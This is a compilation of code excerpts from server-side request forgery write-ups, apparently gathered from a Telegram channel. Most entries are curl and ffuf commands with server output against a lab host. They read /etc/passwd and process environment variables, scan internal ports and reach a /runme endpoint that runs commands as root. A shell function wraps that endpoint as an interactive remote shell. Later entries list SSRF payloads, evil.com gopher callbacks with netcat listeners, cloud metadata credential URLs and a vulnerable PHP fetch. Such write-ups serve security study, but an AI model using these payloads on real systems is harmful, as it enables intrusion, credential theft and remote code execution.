<html>
```

## 64. Unveiling The Techniques Of Finding Server-Side Request Forgery (SSRF) In Web Applications (with a…
- Source: `telegram writeups (verbatim excerpts)`

```
curl -i -s "http://10.129.164.131/load?q=http://<VPN/TUN Adapter IP>:9090/index.html"
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Content-Length: 41
Server: Werkzeug/2.0.2 Python/3.8.12
Date: Thu, 21 Mar 2024 11:26:18 GMT
<html>
</body>
<a>SSRF</a>
<body>
<html>
```

## 65. Unveiling The Techniques Of Finding Server-Side Request Forgery (SSRF) In Web Applications (with a…
- Source: `telegram writeups (verbatim excerpts)`

```
curl -i -s "http://10.129.164.131/load?q=file:///etc/passwd" 
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Content-Length: 926
Server: Werkzeug/2.0.2 Python/3.8.12
Date: Thu, 21 Mar 2024 11:27:17 GMT
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/var/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
_apt:x:100:65534::/nonexistent:/usr/sbin/nologin
```

## 66. Unveiling The Techniques Of Finding Server-Side Request Forgery (SSRF) In Web Applications (with a…
- Source: `telegram writeups (verbatim excerpts)`

```
curl -i -s "http://10.129.164.131/load?q=http://127.0.0.1:1"
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Content-Length: 30
Server: Werkzeug/2.0.2 Python/3.8.12
Date: Thu, 21 Mar 2024 11:36:25 GMT
[Errno 111] Connection refused
```

## 67. Unveiling The Techniques Of Finding Server-Side Request Forgery (SSRF) In Web Applications (with a…
- Source: `telegram writeups (verbatim excerpts)`

```
ffuf -w ./ports.txt:PORT -u "http://10.129.164.131/load?q=http://127.0.0.1:PORT" -fs 30
        /'___\  /'___\           /'___\
       /\ \__/ /\ \__/  __  __  /\ \__/
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/
         \ \_\   \ \_\  \ \____/  \ \_\
          \/_/    \/_/   \/___/    \/_/
       v1.3.1 Kali Exclusive <3
________________________________________________
 :: Method           : GET
 :: URL              : http://10.129.164.131/load?q=http://127.0.0.1:PORT
 :: Wordlist         : PORT: ./ports.txt
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200,204,301,302,307,401,403,405
 :: Filter           : Response size: 30
________________________________________________
80                      [Status: 200, Size: 153, Words: 11, Lines: 8]
5000                    [Status: 200, Size: 64, Words: 3, Lines: 1]
:: Progress: [65535/65535] :: Job [1/1] :: 577 req/sec :: Duration: [0:02:00] :: Errors: 0 ::
```

## 68. Unveiling The Techniques Of Finding Server-Side Request Forgery (SSRF) In Web Applications (with a…
- Source: `telegram writeups (verbatim excerpts)`

```
curl -i -s "http://10.129.164.131/load?q=http://127.0.0.1:5000"
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Content-Length: 64
Server: Werkzeug/2.0.2 Python/3.8.12
Date: Thu, 21 Mar 2024 11:47:16 GMT
<html><body><h1>Hey!</h1><a>Some internal app!</a></body></html>
```

## 69. Unveiling The Techniques Of Finding Server-Side Request Forgery (SSRF) In Web Applications (with a…
- Source: `telegram writeups (verbatim excerpts)`

```
curl -i -s "http://10.129.164.131/load?q=http://internal.app.local/load?q=index.html"
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Content-Length: 83
Server: Werkzeug/2.0.2 Python/3.8.12
Date: Thu, 21 Mar 2024 13:51:15 GMT
<html>
<body>
<h1>Internal Web Application</h1>
<a>Hello World!</a>
</body>
</html>
```

## 70. Unveiling The Techniques Of Finding Server-Side Request Forgery (SSRF) In Web Applications (with a…
- Source: `telegram writeups (verbatim excerpts)`

```
curl -i -s "http://10.129.164.131/load?q=http://internal.app.local/load?q=http://127.0.0.1:1"
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Content-Length: 97
Server: Werkzeug/2.0.2 Python/3.8.12
Date: Thu, 21 Mar 2024 14:52:32 GMT
<html><body><h1>Resource: http127.0.0.1:1</h1><a>unknown url type: http127.0.0.1</a></body></html>
```

## 71. Unveiling The Techniques Of Finding Server-Side Request Forgery (SSRF) In Web Applications (with a…
- Source: `telegram writeups (verbatim excerpts)`

```
curl -i -s "http://10.129.164.131/load?q=http://internal.app.local/load?q=http::////127.0.0.1:1"
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Content-Length: 99
Server: Werkzeug/2.0.2 Python/3.8.12
Date: Thu, 21 Mar 2024 14:55:10 GMT
<html><body><h1>Resource: http://127.0.0.1:1</h1><a>[Errno 111] Connection refused</a></body></html>
```

## 72. Unveiling The Techniques Of Finding Server-Side Request Forgery (SSRF) In Web Applications (with a…
- Source: `telegram writeups (verbatim excerpts)`

```
ffuf -w ./ports.txt:PORT -u "http://10.129.164.131/load?q=http://internal.app.local/load?q=http::////127.0.0.1:PORT" -fr 'Errno[[:blank:]]111'
        /'___\  /'___\           /'___\
       /\ \__/ /\ \__/  __  __  /\ \__/
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/
         \ \_\   \ \_\  \ \____/  \ \_\
          \/_/    \/_/   \/___/    \/_/
       v1.3.1 Kali Exclusive <3
________________________________________________
 :: Method           : GET
 :: URL              : http://10.129.164.131/load?q=http://internal.app.local/load?q=http::////127.0.0.1:PORT
 :: Wordlist         : PORT: ./ports.txt
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200,204,301,302,307,401,403,405
 :: Filter           : Regexp: Errno[[:blank:]]111
________________________________________________
80                      [Status: 200, Size: 153, Words: 5, Lines: 6]
5000                    [Status: 200, Size: 123, Words: 3, Lines: 5]
:: Progress: [65535/65535] :: Job [1/1] :: 249 req/sec :: Duration: [0:04:06] :: Errors: 0 ::
```

## 73. Unveiling The Techniques Of Finding Server-Side Request Forgery (SSRF) In Web Applications (with a…
- Source: `telegram writeups (verbatim excerpts)`

```
curl -i -s "http://10.129.164.131/load?q=http://internal.app.local/load?q=http::////127.0.0.1:5000/"
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Content-Length: 385
Server: Werkzeug/2.0.2 Python/3.8.12
Date: Thu, 21 Mar 2024 20:30:07 GMT
<html><body><h1>Resource: http://127.0.0.1:5000/</h1><a>total 24K
drwxr-xr-x 1 root root 4.0K Oct 19 20:29 .
drwxr-xr-x 1 root root 4.0K Oct 19 20:29 ..
-rw-r--r-- 1 root root   84 Oct 19 16:32 index.html
-rw-r--r-- 1 root root 1.2K Oct 19 16:32 internal.py
-rw-r--r-- 1 root root  691 Oct 19 20:29 internal_local.py
-rwxr-xr-x 1 root root   69 Oct 19 16:32 start.sh
 </a></body></html>
```

## 74. Unveiling The Techniques Of Finding Server-Side Request Forgery (SSRF) In Web Applications (with a…
- Source: `telegram writeups (verbatim excerpts)`

```
curl -i -s "http://10.129.164.131/load?q=http://internal.app.local/load?q=file:://///proc/self/environ" -o -
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Content-Length: 584
Server: Werkzeug/2.0.2 Python/3.8.12
Date: Thu, 21 Mar 2024 16:52:20 GMT
<html><body><h1>Resource: file:///proc/self/environ</h1><a>HOSTNAME=18f236843662PYTHON_VERSION=3.8.12PWD=/appPORT=80PYTHON_SETUPTOOLS_VERSION=57.5.0HOME=/rootLANG=C.UTF-8GPG_KEY=E3FF2839C048B25C084DEBE9B26995E310250568SHLVL=0PYTHON_PIP_VERSION=21.2.4PYTHON_GET_PIP_SHA256=01249aa3e58ffb3e1686b7141b4e9aac4d398ef4ac3012ed9dff8dd9f685ffe0PYTHON_GET_PIP_URL=https://github.com/pypa/get-pip/raw/d781367b97acf0ece7e9e304bf281e99b618bf10/public/get-pip.pyPATH=/usr/local/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin_=/usr/local/bin/python3</a></body></html>
```

## 75. Unveiling The Techniques Of Finding Server-Side Request Forgery (SSRF) In Web Applications (with a…
- Source: `telegram writeups (verbatim excerpts)`

```
curl -i -s "http://10.129.164.131/load?q=http://internal.app.local/load?q=file:://///app/internal_local.py"
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Content-Length: 771
Server: Werkzeug/2.0.2 Python/3.8.12
Date: Thu, 21 Mar 2024 20:40:28 GMT
<html><body><h1>Resource: file:///app/internal_local.py</h1><a>import os
from flask import *
import urllib
import subprocess
basedir = os.path.abspath(os.path.dirname(__file__))
app = Flask(__name__)
def run_command(command):
    p = subprocess.Popen(command, shell=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
    stdout = p.stdout.read()
    stderr = p.stderr.read()
    result = stdout.decode() + " " + stderr.decode()
    return result
@app.route("/")
def index():
    return run_command("ls -lha")
@app.route("/runme")
def runmewithargs():
    command = request.args.get("x")
    if command == "":
        return "Use /runme?x=<CMD>"
    return run_command(command)
if __name__ == "__main__":
    app.run(host="127.0.0.1", port=5000)
</a></body></html>
```

## 76. Unveiling The Techniques Of Finding Server-Side Request Forgery (SSRF) In Web Applications (with a…
- Source: `telegram writeups (verbatim excerpts)`

```
curl -i -s "http://10.129.164.131/load?q=http://internal.app.local/load?q=http::////127.0.0.1:5000/runme?x=whoami"
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Content-Length: 93
Server: Werkzeug/2.0.2 Python/3.8.12
Date: Thu, 21 Mar 2024 20:48:32 GMT
<html><body><h1>Resource: http://127.0.0.1:5000/runme?x=whoami</h1><a>root
 </a></body></html>
```

## 77. Unveiling The Techniques Of Finding Server-Side Request Forgery (SSRF) In Web Applications (with a…
- Source: `telegram writeups (verbatim excerpts)`

```
curl -i -s "http://10.129.164.131/load?q=http://internal.app.local/load?q=http::////127.0.0.1:5000/runme?x=uname -a"
HTTP/1.0 400 Bad request syntax ('GET /load?q=http://internal.app.local/load?q=http::////127.0.0.1:5000/runme?x=uname -a HTTP/1.1')
Connection: close
Content-Type: text/html;charset=utf-8
Content-Length: 586
<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 4.01//EN"
        "http://www.w3.org/TR/html4/strict.dtd">
<html>
    <head>
        <meta http-equiv="Content-Type" content="text/html;charset=utf-8">
        <title>Error response</title>
    </head>
    <body>
        <h1>Error response</h1>
        <p>Error code: 400</p>
        <p>Message: Bad request syntax ('GET /load?q=http://internal.app.local/load?q=http::////127.0.0.1:5000/runme?x=uname -a HTTP/1.1').</p>
        <p>Error code explanation: HTTPStatus.BAD_REQUEST - Bad request syntax or unsupported method.</p>
    </body>
</html>
```

## 78. Unveiling The Techniques Of Finding Server-Side Request Forgery (SSRF) In Web Applications (with a…
- Source: `telegram writeups (verbatim excerpts)`

```
function rce() {
function> while true; do
function while> echo -n "# "; read cmd
function while> ecmd=$(echo -n $cmd | jq -sRr @uri | jq -sRr @uri | jq -sRr @uri)
function while> curl -s -o - "http://10.129.164.131/load?q=http://internal.app.local/load?q=http::////127.0.0.1:5000/runme?x=${ecmd}"
function while> echo ""
function while> done
function> }
```

## 79. Unveiling The Techniques Of Finding Server-Side Request Forgery (SSRF) In Web Applications (with a…
- Source: `telegram writeups (verbatim excerpts)`

```
rce
# uname -a; hostname; whoami
<html><body><h1>Resource: http://127.0.0.1:5000/runme?x=uname%20-a%3B%20hostname%3B%20whoami
</h1><a>Linux a054d48cc0a4 5.8.0-63-generic #71-Ubuntu SMP Tue Jul 13 15:59:12 UTC 2021 x86_64 GNU/Linux
a054d48cc0a4
root
 </a></body></html>
```

## 80. Knock, Knock. Who’s there? SSRF! SSRF who? Redirect SSRF!
- Source: `telegram writeups (verbatim excerpts)`

```
<?php
header('Location: http://169.254.169.254/latest/meta-data');
?>
```

## 81. Vulnerability Vault
- Source: `telegram writeups (verbatim excerpts)`

```
GET /?url=http://google.com/ HTTP/1.1
Host: example.com
```

## 82. Vulnerability Vault
- Source: `telegram writeups (verbatim excerpts)`

```
file:///
dict://
sftp://
ldap://
tftp://
gopher://
```

## 83. Vulnerability Vault
- Source: `telegram writeups (verbatim excerpts)`

```
http://example.com/ssrf.php?url=file:///etc/passwd
http://example.com/ssrf.php?url=file:///C:/Windows/win.ini
```

## 84. Vulnerability Vault
- Source: `telegram writeups (verbatim excerpts)`

```
http://example.com/ssrf.php?dict://evil.com:1337/
evil.com:$ nc -lvp 1337
Connection from [192.168.0.12] port 1337 [tcp/*] accepted (family 2, sport 31126)
CLIENT libcurl 7.40.0
```

## 85. Vulnerability Vault
- Source: `telegram writeups (verbatim excerpts)`

```
http://example.com/ssrf.php?url=http://attacker.com/gopher.php
gopher.php (host it on acttacker.com):-
<?php
   header('Location: gopher://evil.com:1337/_Hi%0Assrf%0Atest');
?>
evil.com:# nc -lvp 1337
Listening on [0.0.0.0] (family 0, port 1337)
Connection from [192.168.0.12] port 1337 [tcp/*] accepted (family 2, sport 49398)
Hi
Testing for SSRF
```

## 86. Vulnerability Vault
- Source: `telegram writeups (verbatim excerpts)`

```
https://localhost:4567/?url=http://127.0.0.1:[portnumber]
#You can use intruder, or script to reitrerate all the major ports to get the response
```

## 87. Vulnerability Vault
- Source: `telegram writeups (verbatim excerpts)`

```
http://169.254.169.254/latest/meta-data/
http://169.254.169.254/latest/user-data/
http://169.254.169.254/latest/meta-data/iam/security-credentials/IAM_USER_ROLE_HERE
http://169.254.169.254/latest/meta-data/iam/security-credentials/PhotonInstance
```

## 88. Vulnerability Vault
- Source: `telegram writeups (verbatim excerpts)`

```
http://4d0cf09b9b2d761a7d87be99d17507bce8b86f3b.flaws.cloud/proxy/[INJECTION PAYLOAD]
http://4d0cf09b9b2d761a7d87be99d17507bce8b86f3b.flaws.cloud/proxy/169.254.169.254/latest/meta-data/iam/security-credentials/flaws/
```

## 89. How to Detect and Mitigate SSRF Vulnerabilities in the Early Coding Cycle
- Source: `telegram writeups (verbatim excerpts)`

```
<?php
$url = $_GET['url'];
$content = file_get_contents($url);
echo $content;
?>
```

## 90. Server-side Request Forgery (SSRF)
- Source: `telegram writeups (verbatim excerpts)`

```
POST /amazon HTTP/1.0
 Content-Type: application/x-www-form-urlencoded
 Content-Length: 56
 
 source=http://target-amazon.com/getallcategories
```

## 91. Full-Blown SSRF to Gain Access to Millions of Users’ Records and Multiple Internal Panels
- Source: `telegram writeups (verbatim excerpts)`

```
const axios = require("axios");
const HOST = "{hostName}";
const sendRequest = async function () {
  try {
    const response = await axios({
      method: "get",
      baseURL: "https://" + HOST,
      url: `/api/v1/workspaces/find/${HOST}`,
    });
    console.log("Response Data: ", response.data);
  } catch (error) {
    console.error("Error: ", error.message);
  }
};
```

## 92. Full-Blown SSRF to Gain Access to Millions of Users’ Records and Multiple Internal Panels
- Source: `telegram writeups (verbatim excerpts)`

```
const axios = require("axios");
const HOST = "{hostName}";
const hostNameValidator = function (hostName) {
  // ...
  // Return true if the hostName is valid and return false if the hostName is invalid
};
const sendRequest = async function (hostName) {
  try {
    const response = await axios({
      method: "get",
      baseURL: "https://" + hostName,
      url: `/api/v1/workspaces/find/${hostName}`,
      // maxRedirects: 0
    });
    console.log("Response Data: ", response.data);
  } catch (error) {
    console.error("Error: ", error.message);
  }
};
if (hostNameValidator(HOST)) {
  sendRequest(HOST);
} else {
  console.log("Invalid Host: ", HOST);
}
```

## 93. CVE-2022–41040 Microsoft Exchange vulnerable to server-side request forgery
- Source: `telegram writeups (verbatim excerpts)`

```
GET /autodiscover/autodiscover.json?
Host: vulnerable.com
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/105.0.0.0 Safari/537.36
Accept: */*
Connection: close
```
